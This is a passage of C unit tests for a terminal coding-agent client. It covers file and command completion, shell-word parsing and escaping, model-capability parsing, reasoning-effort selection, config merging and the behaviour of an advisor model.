    const char *files[] = { "Makefile", "README.md", "src/term.c", "src/tools.c", "src/deep/er/terminal_notes.md", "tests/test_unit.c",
                            "docs/term.md", "docs/guide/intro.md", ".git/config", "node_modules/pkg/term.js", "a b/spaced.txt", "../lib/parser.c", "../lib/parse_util.h" };
    for (size_t i = 0; i < sizeof files / sizeof *files; i++) {
        char *d = xstrdup(files[i]), *sl = strrchr(d, '/');
        if (sl) { *sl = 0; CHECK(mkdir_p(d) == 0); }
        free(d);
        CHECK(write_whole_file(files[i], "x\n", 2) == 0);
    }
    file_match *m; int n;

    n = file_complete("", false, 50, &m);                     /* nothing typed yet: the directory itself, in order */
    CHECK(n == 5); CHECK_STR(match_at(m, n, 0), "Makefile"); CHECK_STR(match_at(m, n, 1), "README.md");
    CHECK_STR(match_at(m, n, 2), "docs/"); CHECK(n > 2 && m[2].dir); CHECK_STR(match_at(m, n, 4), "tests/");
    CHECK(!match_has(m, n, ".git/") && !match_has(m, n, "node_modules/") && !match_has(m, n, "a b/"));
    file_matches_free(m, n);

    n = file_complete("term", false, 50, &m);                 /* a name is a hint, not a path: found wherever it is */
    CHECK_STR(match_at(m, n, 0), "docs/term.md"); CHECK_STR(match_at(m, n, 1), "src/term.c");
    CHECK_STR(match_at(m, n, 2), "src/deep/er/terminal_notes.md");   /* the nearer ones first */
    CHECK(n == 3);                                            /* nothing out of .git or node_modules */
    file_matches_free(m, n);

    n = file_complete("te", false, 50, &m);                   /* in the directory itself first, then below, then "contains" */
    CHECK_STR(match_at(m, n, 0), "tests/"); CHECK(match_has(m, n, "src/term.c")); CHECK(match_has(m, n, "tests/test_unit.c"));
    file_matches_free(m, n);

    n = file_complete("UNIT", false, 50, &m);                 /* part of the name, in any case */
    CHECK(n == 1); CHECK_STR(match_at(m, n, 0), "tests/test_unit.c");
    file_matches_free(m, n);

    n = file_complete("tlc", false, 50, &m);                  /* last resort: the letters in that order (ToLs.C) */
    CHECK(n == 1); CHECK_STR(match_at(m, n, 0), "src/tools.c");
    file_matches_free(m, n);

    n = file_complete("src/t", false, 50, &m);                /* a directory in front: the search is below it */
    CHECK_STR(match_at(m, n, 0), "src/term.c"); CHECK_STR(match_at(m, n, 1), "src/tools.c");
    CHECK_STR(match_at(m, n, 2), "src/deep/er/terminal_notes.md"); CHECK(n == 3);
    file_matches_free(m, n);

    n = file_complete("../lib/pa", false, 50, &m);            /* ... also when it is outside the working directory */
    CHECK(n == 2); CHECK_STR(match_at(m, n, 0), "../lib/parse_util.h"); CHECK_STR(match_at(m, n, 1), "../lib/parser.c");
    file_matches_free(m, n);

    n = file_complete("..", false, 50, &m);                   /* what was typed is a directory: going into it comes first */
    CHECK_STR(match_at(m, n, 0), "../"); CHECK(n >= 1 && m[0].dir);
    file_matches_free(m, n);
    n = file_complete("src", false, 50, &m);
    CHECK_STR(match_at(m, n, 0), "src/"); CHECK(n == 1);      /* (and once only) */
    file_matches_free(m, n);

    n = file_complete("d", true, 50, &m);                     /* directories only (/cd) */
    CHECK_STR(match_at(m, n, 0), "docs/"); CHECK(match_has(m, n, "src/deep/")); CHECK(!match_has(m, n, "docs/term.md"));
    file_matches_free(m, n);

    n = file_complete("te", false, 2, &m); CHECK(n == 2); file_matches_free(m, n);     /* never more than asked for */
    n = file_complete("no-such-thing", false, 50, &m); CHECK(n == 0); file_matches_free(m, n);
    n = file_complete("nowhere/x", false, 50, &m); CHECK(n == 0); file_matches_free(m, n);

    /* "@name" as sent: the one file by that name */
    int hits = 0; sbuf names; sb_init(&names);
    char *f = file_find_named("test_unit.c", &hits, &names); CHECK_STR(f, "tests/test_unit.c"); CHECK(hits == 1); free(f);
    f = file_find_named("deep/er/terminal_notes.md", &hits, NULL); CHECK_STR(f, "src/deep/er/terminal_notes.md"); free(f);   /* or path ending */
    f = file_find_named("unit.c", &hits, NULL); CHECK(f == NULL && hits == 0);         /* a whole name, not a part of one */
    f = file_find_named("deep", &hits, NULL); CHECK(f == NULL && hits == 0);           /* files, not directories */
    f = file_find_named("../lib/nope.c", &hits, NULL); CHECK(f == NULL && hits == 0);  /* a place was named: no guessing */
    CHECK(write_whole_file("docs/guide/term.c", "x\n", 2) == 0);
    sleep(2);                                                                           /* (the listing is kept for a moment) */
    sb_clear(&names);
    f = file_find_named("term.c", &hits, &names); CHECK(f == NULL && hits == 2);        /* two of them: neither is guessed */
    CHECK(names.data && strstr(names.data, "src/term.c") && strstr(names.data, "docs/guide/term.c"));
    sb_free(&names);

    /* a "!line" is the shell's: which word the cursor is in, and whether a command goes there */
    bool prog = false;
    CHECK(shell_word("!", 1, &prog) == 1 && prog);
    CHECK(shell_word("!gi", 3, &prog) == 1 && prog);
    CHECK(shell_word("!git st", 7, &prog) == 5 && !prog);              /* an argument */
    CHECK(shell_word("!git ", 5, &prog) == 5 && !prog);                /* ... also one that has not been started */
    CHECK(shell_word("!cat a.c | gre", 14, &prog) == 11 && prog);      /* after a pipe a command again */
    CHECK(shell_word("!make && ./te", 13, &prog) == 9 && prog);
    CHECK(shell_word("!sort <in", 9, &prog) == 7 && !prog);            /* a redirection is followed by a file */
    CHECK(shell_word("!cc --out=bu", 12, &prog) == 10 && !prog);       /* and so may a '=' be */
    CHECK(shell_word("!echo \"two wor", 14, &prog) == -1);            /* inside quotes it is text: nothing to complete */
    CHECK(shell_word("!echo 'it' sr", 13, &prog) == 11 && !prog);      /* ... which ends where they do */
    CHECK(shell_word("!echo it\\'s sr", 14, &prog) == 12 && !prog);    /* an escaped quote opens nothing */
    CHECK(shell_word("!ls my\\ fi", 10, &prog) == 4 && !prog);         /* and an escaped blank is part of the word */
    CHECK(shell_word("!git st", 0, &prog) == -1);
    char *esc = shell_escape("src/deep/term-notes_v2.md"); CHECK_STR(esc, "src/deep/term-notes_v2.md"); free(esc);
    esc = shell_escape("~/a(1)&b$c.txt"); CHECK_STR(esc, "~/a\\(1\\)\\&b\\$c.txt"); free(esc);   /* what the shell would take apart */
    esc = shell_escape("caf\xc3\xa9.md"); CHECK_STR(esc, "caf\xc3\xa9.md"); free(esc);

    /* ... and the programs $PATH has for it */
    char *path_was = getenv("PATH") ? xstrdup(getenv("PATH")) : NULL;
    const char *bins[] = { "bin1/zzcrow-long", "bin1/zzcrow", "bin2/zzcrow", "bin2/zzcroak", "bin1/zzcrow.txt" };
    CHECK(mkdir_p("bin1/zzcrowdir") == 0 && mkdir_p("bin2") == 0);
    for (size_t i = 0; i < sizeof bins / sizeof *bins; i++)
        CHECK(write_whole_file(bins[i], "#!/bin/sh\n", 10) == 0 && chmod(bins[i], strstr(bins[i], ".txt") ? 0644 : 0755) == 0);
    sbuf pv; sb_init(&pv); sb_printf(&pv, "%s/bin1:%s/nowhere::%s/bin2", proj, proj, proj);
    setenv("PATH", pv.data, 1);
    n = command_complete("zzcro", 50, &m);                    /* the short names first, each once; no text file, no directory */
    CHECK(n == 3); CHECK_STR(match_at(m, n, 0), "zzcrow"); CHECK_STR(match_at(m, n, 1), "zzcroak"); CHECK_STR(match_at(m, n, 2), "zzcrow-long");
    file_matches_free(m, n);
    n = command_complete("zzcro", 2, &m); CHECK(n == 2); file_matches_free(m, n);
    n = command_complete("zz-none", 50, &m); CHECK(n == 0); file_matches_free(m, n);
    if (path_was) setenv("PATH", path_was, 1); else unsetenv("PATH");
    free(path_was); sb_free(&pv);

    CHECK(chdir(old) == 0);
    char cmd[400]; snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir); if (system(cmd)) {}
}

/* ---------- /api/show ---------- */
static void test_model_info(void) {
    model_info mi;
    model_info_parse("{\"model_info\":{\"general.architecture\":\"gptoss\",\"gptoss.context_length\":131072},"
                     "\"parameters\":\"top_k 20\\ndraft_num_predict              4\\ntemperature 1\","
                     "\"details\":{\"family\":\"gptoss\",\"parameter_size\":\"20.9B\"},"
                     "\"capabilities\":[\"completion\",\"tools\",\"thinking\"]}", &mi);
    CHECK(mi.context_length == 131072 && mi.draft == 4);
    CHECK_STR(mi.family, "gptoss");
    CHECK(mi.caps_known && mi.tools && mi.thinking);
    /* a chat-only model, no draft head */
    model_info_parse("{\"model_info\":{\"llama.context_length\":8192},\"details\":{\"family\":\"llama\"},\"capabilities\":[\"completion\"]}", &mi);
    CHECK(mi.context_length == 8192 && mi.draft == -1 && mi.caps_known && !mi.tools && !mi.thinking);
    /* an older server: no capabilities[] at all — the caller falls back on /api/tags */
    model_info_parse("{\"model_info\":{\"llama.context_length\":4096}}", &mi);
    CHECK(mi.context_length == 4096 && !mi.caps_known && !mi.family[0]);
    /* not JSON, or nothing at all */
    model_info_parse("<html>502</html>", &mi); CHECK(mi.context_length == 0 && mi.draft == -1 && !mi.caps_known);
    model_info_parse(NULL, &mi); CHECK(mi.context_length == 0 && mi.draft == -1);
}

/* ---------- effort: what a model can be set to, and what is sent as "think" ---------- */
static model_info mi_of(const char *show_json) { model_info mi; model_info_parse(show_json, &mi); return mi; }
static bool same_level(const char *a, const char *b) { return a && b ? !strcmp(a, b) : a == b; }
#define THINKS(mi, when, quiet, followup, effort, kind, lvl) do { const char *_l = NULL; \
    think_kind _k = think_decide((when), (quiet), (followup), (effort), &(mi), &_l); \
    if (_k == (kind) && same_level(_l, (lvl))) g_pass++; \
    else { g_fail++; fprintf(stderr, "  FAIL %s:%d: think_decide -> %d \"%s\", wanted %d \"%s\"\n", __FILE__, __LINE__, (int)_k, _l ? _l : "", (int)(kind), (lvl) ? (lvl) : ""); } } while (0)
/* the suggested next message: the cleaned first line of the model's reply, or nothing */
static void test_suggest(void) {
    char *t;
    t = suggest_clean("Run the tests again and show me the failures", false);
    CHECK_STR(t, "Run the tests again and show me the failures"); free(t);
    t = suggest_clean("  \"Now add a test for that.\"\n\nExplanation: more text", false);
    CHECK_STR(t, "Now add a test for that."); free(t);
    t = suggest_clean("User: yes, go ahead", false);
    CHECK_STR(t, "yes, go ahead"); free(t);
    t = suggest_clean("`commit it`", false);
    CHECK_STR(t, "commit it"); free(t);
    t = suggest_clean("ok\x1b[31m red\x07", false);            /* control bytes are dropped: the field draws them raw */
    CHECK_STR(t, "ok[31m red"); free(t);
    CHECK(suggest_clean("NO_SUGGESTION", false) == NULL);
    CHECK(suggest_clean("   \n", false) == NULL);
    CHECK(suggest_clean("", false) == NULL);
    CHECK(suggest_clean(NULL, false) == NULL);
    CHECK(suggest_clean("a complete sentence", true) == NULL);   /* cut off by the token cap: not offered */
    char long_msg[400]; memset(long_msg, 'x', sizeof long_msg - 1); long_msg[sizeof long_msg - 1] = 0;
    t = suggest_clean(long_msg, false);
    CHECK(t && strlen(t) == SUGGEST_MAX);
    free(t);
    /* a multi-byte character at the cut is not split */
    char big[300]; memset(big, 'a', 199); big[199] = (char)0xC3; big[200] = (char)0xA5; big[201] = 0;   /* å straddles byte 200 */
    t = suggest_clean(big, false);
    CHECK(t && strlen(t) == 199);
    free(t);
}

static void test_config_merge(void) {
    const char *base = "# h\nmode=manual\nthink=-1\neffort.a=b:c=low\nshow_bash=1\n";
    /* another session turned parallel on and changed an effort; this one changed the mode only */
    const char *theirs = "# h\nmode=manual\nthink=-1\neffort.a=b:c=high\nshow_bash=1\nparallel=on\n";
    const char *ours = "# h\nmode=auto\nthink=-1\neffort.a=b:c=low\nshow_bash=1\n";
    char *m = config_merge(base, ours, theirs);
    CHECK(strstr(m, "mode=auto\n") && strstr(m, "parallel=on\n") && strstr(m, "effort.a=b:c=high\n") && !strstr(m, "=low"));
    free(m);
    /* this session deleted a key it had: it stays deleted; the other one deleted one this one did not touch: gone */
    m = config_merge("a=1\nb=2\nc=3\n", "a=1\nc=3\n", "a=1\nb=2\n");
    CHECK(strstr(m, "a=1\n") && !strstr(m, "b=") && !strstr(m, "c="));
    free(m);
    /* a key changed here beats the file's; a key added here is kept; no base (nothing was loaded): ours is all there is */
    m = config_merge("a=1\n", "a=2\nn=1\n", "a=3\n");
    CHECK(strstr(m, "a=2\n") && strstr(m, "n=1\n") && !strstr(m, "a=3"));
    free(m);
    m = config_merge(NULL, "a=2\n", "a=3\nz=1\n");
    CHECK(strstr(m, "a=2\n") && !strstr(m, "a=3") && strstr(m, "z=1\n"));
    free(m);
}

static void test_effort(void) {
    model_info none  = mi_of("{\"capabilities\":[\"completion\",\"tools\"]}");
    model_info onoff = mi_of("{\"details\":{\"family\":\"qwen3\"},\"capabilities\":[\"completion\",\"thinking\"]}");
    model_info oss   = mi_of("{\"details\":{\"family\":\"gptoss\"},\"capabilities\":[\"thinking\"]}");
    model_info q38   = mi_of("{\"details\":{\"family\":\"qwen35\"},\"capabilities\":[\"thinking\"],\"modelfile\":\"# made by ollama\\nFROM /blob\\nRENDERER qwen3.8\\nPARSER qwen3.5\\n\"}");
    model_info q35   = mi_of("{\"details\":{\"family\":\"qwen35\"},\"capabilities\":[\"thinking\"],\"modelfile\":\"FROM /blob\\nRENDERER qwen3.5\\n\"}");
    model_info decl  = mi_of("{\"details\":{\"family\":\"qwen35\"},\"capabilities\":[\"thinking\"],\"modelfile\":\"RENDERER qwen3.8\\n\","
                             "\"thinking\":{\"values\":[false,\"low\",\"medium\",\"xhigh\"],\"default\":\"medium\"}}");
    model_info cloud = mi_of("{\"capabilities\":[\"completion\"],\"thinking\":{\"values\":[\"low\",\"high\",\"max\"],\"default\":\"max\"}}");

    /* what each offers: the server's list when it sends one, else the table, else on/off */
    CHECK(!none.thinking && !none.think_off && !none.think_on && none.n_think_levels == 0);
    CHECK(onoff.think_off && onoff.think_on && onoff.n_think_levels == 0 && !onoff.think_declared); CHECK_STR(onoff.think_default, "on");
    CHECK(!oss.think_off && !oss.think_on && oss.n_think_levels == 3); CHECK_STR(oss.think_levels[0], "low"); CHECK_STR(oss.think_levels[2], "high"); CHECK_STR(oss.think_default, "medium");
    CHECK_STR(q38.renderer, "qwen3.8"); CHECK(q38.think_off && !q38.think_on && q38.n_think_levels == 3);
    CHECK(q35.think_on && q35.n_think_levels == 0);                       /* the same family without that renderer is on/off */
    CHECK(decl.think_declared && decl.think_off && !decl.think_on && decl.n_think_levels == 3); CHECK_STR(decl.think_levels[2], "xhigh");   /* declared beats the table */
    CHECK(cloud.thinking && !cloud.think_off && cloud.n_think_levels == 3); CHECK_STR(cloud.think_default, "max");   /* it says how it thinks: it thinks */

    CHECK(effort_name_ok("xhigh") && effort_name_ok("off") && !effort_name_ok("") && !effort_name_ok("High") && !effort_name_ok("a b") && !effort_name_ok("0123456789abcdefg"));
    CHECK(effort_supported(&oss, "high") == 1 && effort_supported(&oss, "off") == 0 && effort_supported(&oss, "on") == 0 && effort_supported(&oss, "max") == 0);
    CHECK(effort_supported(&onoff, "off") == 1 && effort_supported(&onoff, "on") == 1 && effort_supported(&onoff, "high") == -1 && effort_supported(&onoff, "xhigh") == 0);
    CHECK(effort_supported(&none, "off") == 0 && effort_supported(&none, "high") == 0);
    CHECK(effort_supported(&decl, "xhigh") == 1 && effort_supported(&decl, "high") == 0);

    bool mapped;
    CHECK_STR(effort_resolve(&decl, "high", &mapped), "xhigh"); CHECK(mapped);    /* saved under 0.33, run under 0.34.3 */
    CHECK_STR(effort_resolve(&oss, "max", &mapped), "high"); CHECK(mapped);
    CHECK_STR(effort_resolve(&oss, "low", &mapped), "low"); CHECK(!mapped);
    CHECK_STR(effort_resolve(&onoff, "high", &mapped), "high"); CHECK(!mapped);   /* passed on as it is */
    CHECK(effort_resolve(&decl, "ultra", NULL) == NULL && effort_resolve(&oss, "off", NULL) == NULL && effort_resolve(&onoff, "xhigh", NULL) == NULL);
    CHECK(effort_resolve(&none, "high", NULL) == NULL && effort_resolve(&oss, NULL, NULL) == NULL);

    /* the table of effort entries */
    CHECK(effort_get("m:7b") == NULL);
    effort_set("m:7b", "high"); effort_set("reg:5000/ns/other", "off"); effort_set("m:7b", "low");
    CHECK_STR(effort_get("m:7b"), "low"); CHECK_STR(effort_get("reg:5000/ns/other"), "off"); CHECK(g_cfg.n_efforts == 2);
    effort_set("plain", "on"); CHECK_STR(effort_get("plain:latest"), "on");   /* one model to the server */
    effort_set("plain:latest", "off"); CHECK_STR(effort_get("plain"), "off"); CHECK(g_cfg.n_efforts == 3);
    effort_set("m:7b", NULL); CHECK(effort_get("m:7b") == NULL && g_cfg.n_efforts == 2);
    effort_set("reg:5000/ns/other", NULL); effort_set("plain", NULL); effort_set("never-set", NULL); CHECK(g_cfg.n_efforts == 0);
    CHECK(model_same("a:latest", "a") && model_same("a", "a") && !model_same("a:7b", "a") && !model_same("a", NULL) && !model_same("reg:5000/ns/m", "reg:5000/ns/n"));
    CHECK(model_is_cloud("gpt-oss:120b-cloud") && model_is_cloud("kimi-k3:cloud") && !model_is_cloud("cloud") && !model_is_cloud("cloudy:7b") && !model_is_cloud(NULL));

    /* think_decide(when, quiet, followup, effort): when -1 auto / 0 off / 1 every call */
    /* a model that cannot think is never sent anything but false */
    THINKS(none, -1, false, false, NULL, THINK_OMIT, NULL);  THINKS(none, 1, false, false, NULL, THINK_OMIT, NULL);
    THINKS(none, 0, false, false, NULL, THINK_FALSE, NULL);  THINKS(none, 1, true, false, NULL, THINK_FALSE, NULL);
    THINKS(none, -1, true, false, NULL, THINK_OMIT, NULL);   THINKS(none, 1, false, false, "high", THINK_OMIT, NULL);
    /* on/off, nothing set: the old behaviour */
    THINKS(onoff, -1, false, false, NULL, THINK_OMIT, NULL); THINKS(onoff, -1, false, true, NULL, THINK_FALSE, NULL);
    THINKS(onoff, 1, false, false, NULL, THINK_TRUE, NULL);  THINKS(onoff, 1, false, true, NULL, THINK_TRUE, NULL);
    THINKS(onoff, 0, false, false, NULL, THINK_FALSE, NULL); THINKS(onoff, 1, true, false, NULL, THINK_FALSE, NULL);
    THINKS(onoff, -1, false, false, "on", THINK_TRUE, NULL); THINKS(onoff, -1, false, true, "on", THINK_FALSE, NULL);
    THINKS(onoff, 1, false, true, "off", THINK_FALSE, NULL);                                /* off for this model beats /think on */
    /* a name passed on in hope is "on" to such a model: it rests for the tool rounds like on does */
    THINKS(onoff, -1, false, false, "high", THINK_LEVEL, "high"); THINKS(onoff, -1, false, true, "high", THINK_FALSE, NULL);
    THINKS(onoff, 1, false, true, "high", THINK_LEVEL, "high");
    /* a level of the model's own is part of the prompt: every call that shares it carries it */
    THINKS(q38, -1, false, false, "low", THINK_LEVEL, "low"); THINKS(q38, -1, false, true, "low", THINK_LEVEL, "low");
    THINKS(q38, -1, true, true, "low", THINK_LEVEL, "low");                                  /* compaction: the conversation's own prompt */
    THINKS(q38, -1, true, false, "low", THINK_FALSE, NULL);                                  /* the memory update: a prompt of its own */
    THINKS(q38, 0, false, false, "low", THINK_FALSE, NULL);                                  /* /think off */
    THINKS(q38, -1, false, false, NULL, THINK_OMIT, NULL); THINKS(q38, -1, false, true, NULL, THINK_FALSE, NULL);
    THINKS(q38, 1, false, false, NULL, THINK_LEVEL, "medium");                               /* no "true" for it: its default, by name */
    THINKS(q38, -1, false, false, "max", THINK_LEVEL, "high");                               /* as hard as it goes */
    THINKS(decl, -1, false, true, "high", THINK_LEVEL, "xhigh");
    THINKS(decl, -1, false, false, "ultra", THINK_OMIT, NULL);                               /* a saved level it no longer has: left to the model */
    /* gpt-oss cannot stop: never false, and nothing that changes the prompt between two calls that share it */
    THINKS(oss, -1, false, false, NULL, THINK_OMIT, NULL); THINKS(oss, -1, false, true, NULL, THINK_OMIT, NULL);
    THINKS(oss, -1, true, true, NULL, THINK_OMIT, NULL);                                     /* compaction */
    THINKS(oss, -1, true, false, NULL, THINK_LEVEL, "low");                                  /* memory update: as little as it can */
    THINKS(oss, 0, false, false, NULL, THINK_LEVEL, "low"); THINKS(oss, 0, false, true, "high", THINK_LEVEL, "low");
    THINKS(oss, 1, false, false, NULL, THINK_LEVEL, "medium"); THINKS(oss, 1, true, true, NULL, THINK_LEVEL, "medium");
    THINKS(oss, -1, false, true, "high", THINK_LEVEL, "high"); THINKS(oss, -1, true, true, "high", THINK_LEVEL, "high");
    THINKS(oss, -1, true, false, "high", THINK_LEVEL, "low");
    THINKS(oss, -1, false, false, "off", THINK_OMIT, NULL);                                  /* from a hand-edited config: not something it can do, so left to the model */
    THINKS(cloud, 1, false, false, NULL, THINK_LEVEL, "max");
    /* glimmer writes its "off" into the top of the prompt like any level ("Reasoning strength: none."): no flip mid-prompt */
    model_info glim = mi_of("{\"details\":{\"family\":\"muse-glimmer\"},\"capabilities\":[\"thinking\"]}");
    model_info glimd = mi_of("{\"details\":{\"family\":\"muse-glimmer\"},\"capabilities\":[\"thinking\"],\"thinking\":{\"values\":[false,\"low\",\"medium\",\"high\",\"max\"],\"default\":\"high\"}}");
    CHECK(glim.think_off && glim.think_off_top && glim.n_think_levels == 4 && glimd.think_off_top && glimd.think_declared && !q38.think_off_top && !onoff.think_off_top);
    THINKS(glim, -1, false, false, NULL, THINK_OMIT, NULL); THINKS(glim, -1, false, true, NULL, THINK_OMIT, NULL);
    THINKS(glimd, 1, false, true, NULL, THINK_LEVEL, "high"); THINKS(glimd, 1, true, true, NULL, THINK_LEVEL, "high");   /* compaction under /think on */
    THINKS(glim, -1, true, false, NULL, THINK_FALSE, NULL);  /* the memory update has a prompt of its own */
    THINKS(glim, 0, false, true, NULL, THINK_FALSE, NULL);   /* and off for good is the same on every call */
}

/* ---------- the advisor: where it runs, what it is shown ---------- */
static void test_advisor(void) {
    advisor_plan p;
    char *old_model = g_cfg.model; int old_ctx = g_cfg.num_ctx, old_actx = g_cfg.advisor_ctx, old_guid = g_cfg.advisor_guidance;
    g_cfg.model = "small:7b"; g_cfg.num_ctx = 32768; g_cfg.advisor_ctx = 0; g_cfg.advisor_guidance = GUIDANCE_NORMAL;
    const size_t BRIEF_NORMAL = ADVISOR_GUIDANCE[GUIDANCE_NORMAL].brief_max;
    advisor_plan_for("big:70b", 131072, &p);           /* another local model: a window of its own, memory back at once */
    CHECK(!p.same && !p.cloud && p.window == 16384 && p.send_ctx == 16384 && p.reply == 5461); CHECK_STR(p.keep_alive, "0");
    CHECK(p.budget == (size_t)(16384 - 5461 - 256) * 3);
    g_cfg.advisor_ctx = 65536; advisor_plan_for("big:70b", 8192, &p);   /* never more than it was trained for */
    CHECK(p.window == 8192 && p.send_ctx == 8192 && p.reply == 2730);
    advisor_plan_for("big:70b", 0, &p); CHECK(p.window == 65536 && p.reply == ADVISOR_REPLY_MAX && p.budget == BRIEF_NORMAL);   /* however large: reading it is the wait */
    g_cfg.advisor_guidance = GUIDANCE_STRONG; advisor_plan_for("big:70b", 0, &p); CHECK(p.budget == ADVISOR_GUIDANCE[GUIDANCE_STRONG].brief_max && p.budget > BRIEF_NORMAL);   /* strong: shown more of it */
    g_cfg.advisor_guidance = GUIDANCE_NORMAL;
    g_cfg.advisor_ctx = 0; g_cfg.num_ctx = 0; advisor_plan_for("big:70b", 131072, &p);
    CHECK(p.window == ADVISOR_CTX_UNSET && p.send_ctx == 0);                                 /* left to the server: plan for little */
    g_cfg.num_ctx = 512; advisor_plan_for("small:7b", 131072, &p); CHECK(p.window == 512 && p.budget == ADVISOR_BRIEF_MIN);   /* too small to plan for: a floor, not an underflow */
    g_cfg.advisor_ctx = 100; advisor_plan_for("big:70b", 0, &p); CHECK(p.budget == ADVISOR_BRIEF_MIN); g_cfg.advisor_ctx = 0;
    g_cfg.num_ctx = 65536; advisor_plan_for("small:7b", 131072, &p);   /* the main model itself: called exactly as it always is */
    CHECK(p.same && !p.cloud && p.window == 65536 && p.send_ctx == 0 && p.keep_alive == NULL);
    g_cfg.model = "small"; advisor_plan_for("small:latest", 0, &p); CHECK(p.same); g_cfg.model = "small:7b";
    g_cfg.advisor_ctx = 8192; advisor_plan_for("gpt-oss:120b-cloud", 131072, &p);           /* a cloud model: nothing of ours to set */
    CHECK(p.cloud && !p.same && p.window == ADVISOR_CTX_CLOUD && p.send_ctx < 0); CHECK_STR(p.keep_alive, "");
    advisor_plan_for("tiny:cloud", 8192, &p); CHECK(p.window == 8192);
    /* a hosted API: runs elsewhere like a cloud model, with a larger answer (paid by the token used) */
    advisor_plan_for("xai:grok-4.7", 0, &p);
    CHECK(p.api && p.cloud && !p.same && p.send_ctx < 0 && p.window == ADVISOR_CTX_API && p.reply == ADVISOR_REPLY_API && p.budget == BRIEF_NORMAL); CHECK_STR(p.keep_alive, "");
    advisor_plan_for("anthropic:claude-opus-5", 1000000, &p); CHECK(p.api && p.window == 1000000 && p.reply == ADVISOR_REPLY_API);
    advisor_plan_for("openai:gpt-5.2", 0, &p); CHECK(p.api);
    advisor_plan_for("qwen3:32b", 0, &p); CHECK(!p.api && !p.cloud);   /* a tag is not a provider */
    g_cfg.model = "anthropic:claude-opus-5"; advisor_plan_for("anthropic:claude-opus-5", 0, &p);   /* a hosted main model as its own advisor: still its API, never Ollama */
    CHECK(p.same && p.api && p.cloud && p.send_ctx < 0 && p.window == ADVISOR_CTX_API && p.reply == ADVISOR_REPLY_API); CHECK_STR(p.keep_alive, "");
    g_cfg.model = old_model; g_cfg.num_ctx = old_ctx; g_cfg.advisor_ctx = old_actx;

    cJSON *msgs = cJSON_CreateArray();
    cJSON *m = cJSON_CreateObject(); cJSON_AddStringToObject(m, "role", "user"); cJSON_AddStringToObject(m, "content", "fix the parser"); cJSON_AddItemToArray(msgs, m);
    sbuf rules; sb_init(&rules); sb_puts(&rules, "RULES-HEAD\n"); for (int i = 0; i < 3000; i++) sb_puts(&rules, "rule "); sb_puts(&rules, "\nDONTS-AT-THE-END");
    char *b = advisor_brief(msgs, 0, 20000, "Working directory: /w · Linux x86_64", true, rules.data, "  Is my plan right?", 400);
    CHECK(strstr(b, "# Environment\nWorking directory: /w") == b);
    CHECK(strstr(b, "plan mode") != NULL);
    CHECK(strstr(b, "RULES-HEAD") && strstr(b, "DONTS-AT-THE-END") && strstr(b, "bytes cut"));   /* the rules lose their middle, not their end */
    CHECK(strstr(b, "# The agent's conversation so far\n") && strstr(b, "[user]\nfix the parser\n\n# What the agent asks you\nIs my plan right?\n"));
    const char *tail = "do not call tools.\n"; CHECK(strlen(b) > strlen(tail) && !strcmp(b + strlen(b) - strlen(tail), tail));   /* what a cut prompt keeps */
    CHECK(strlen(b) < 20000 && strstr(b, "under about 400 words"));
    free(b);
    b = advisor_brief(msgs, 0, 20000, "env", false, NULL, NULL, 700);
    CHECK(strstr(b, "under about 700 words") != NULL);
    CHECK(strstr(b, "(It did not say.") && !strstr(b, "plan mode") && !strstr(b, "project's rules"));
    free(b); sb_free(&rules); cJSON_Delete(msgs);

    CHECK_STR(strip_think_block("plain advice"), "plain advice");
    CHECK_STR(strip_think_block("  \n<think>hmm\nhmm</think>\n\nADVICE"), "ADVICE");
    CHECK_STR(strip_think_block("<think>never finished"), "");
    CHECK_STR(strip_think_block("say <think> later"), "say <think> later");

    /* a review or a check that finds nothing to change */
    CHECK(advisor_approves("LGTM") && advisor_approves("  LGTM.") && advisor_approves("**LGTM** — nothing to add") && advisor_approves("lgtm\n"));
    CHECK(advisor_approves("LGTM — the change is correct and complete, and the tests cover it."));   /* a sentence of its own is still a yes */
    CHECK(advisor_approves("LGTM: the fix is right and the tests still pass."));
    CHECK(!advisor_approves("LGTM, but the test for the empty field is missing: add it to tests/test_parse.c") && !advisor_approves("Not yet: run the tests") && !advisor_approves(""));
    CHECK(!advisor_approves("LGTM. You should still run the tests.") && !advisor_approves("LGTM once the import is fixed"));
    CHECK(!advisor_approves("LGTM overall. The parser now handles empty fields, the tests pass, and the change is small, which is good; one more thing to consider is the docs"));   /* too long to be only a yes */
    /* the levels, by name */
    CHECK(!ADVISOR_GUIDANCE[GUIDANCE_LIGHT].step_in && ADVISOR_GUIDANCE[GUIDANCE_NORMAL].step_in && ADVISOR_GUIDANCE[GUIDANCE_STRONG].step_in && ADVISOR_GUIDANCE[GUIDANCE_MAX].step_in);
    CHECK(tool_result_failed("bash", "make: *** [all] Error 1\nexit code: 2", false) && !tool_result_failed("bash", "ok\nexit code: 0", false));
    CHECK(!tool_result_failed("bash", "the log says exit code: 1 somewhere\nexit code: 0", false));   /* the command's own last line counts */
    CHECK(tool_result_failed("read_file", "error: no such file", true) && !tool_result_failed("read_file", "exit code: 3 is what the file says", false));
    CHECK(!tool_result_failed("advisor", "error: the advisor has been consulted 6 times", true) && !tool_result_failed("bash", NULL, false));
    CHECK(advisor_guidance_parse("strong") == GUIDANCE_STRONG && advisor_guidance_parse("MAX") == GUIDANCE_MAX && advisor_guidance_parse("ultra") == -1);
    CHECK(ADVISOR_GUIDANCE[GUIDANCE_NORMAL].uses == 3 && !ADVISOR_GUIDANCE[GUIDANCE_NORMAL].review && ADVISOR_GUIDANCE[GUIDANCE_STRONG].review && ADVISOR_GUIDANCE[GUIDANCE_MAX].check_first_edit);
    for (int i = 0; i < GUIDANCE_COUNT; i++) CHECK(ADVISOR_GUIDANCE[i].desc && *ADVISOR_GUIDANCE[i].desc && ADVISOR_GUIDANCE[i].name && *ADVISOR_GUIDANCE[i].name);
    CHECK(!ADVISOR_GUIDANCE[GUIDANCE_NORMAL].check_first_edit && ADVISOR_GUIDANCE[GUIDANCE_NORMAL].step_in && !ADVISOR_GUIDANCE[GUIDANCE_LIGHT].step_in && !ADVISOR_GUIDANCE[GUIDANCE_LIGHT].review);
    /* the review: strong only for a request that changed a lot, max for any change */
    CHECK(ADVISOR_GUIDANCE[GUIDANCE_STRONG].review && !ADVISOR_GUIDANCE[GUIDANCE_STRONG].review_any && !ADVISOR_GUIDANCE[GUIDANCE_STRONG].check_first_edit);
    CHECK(ADVISOR_GUIDANCE[GUIDANCE_MAX].review && ADVISOR_GUIDANCE[GUIDANCE_MAX].review_any && !ADVISOR_GUIDANCE[GUIDANCE_NORMAL].review_any);
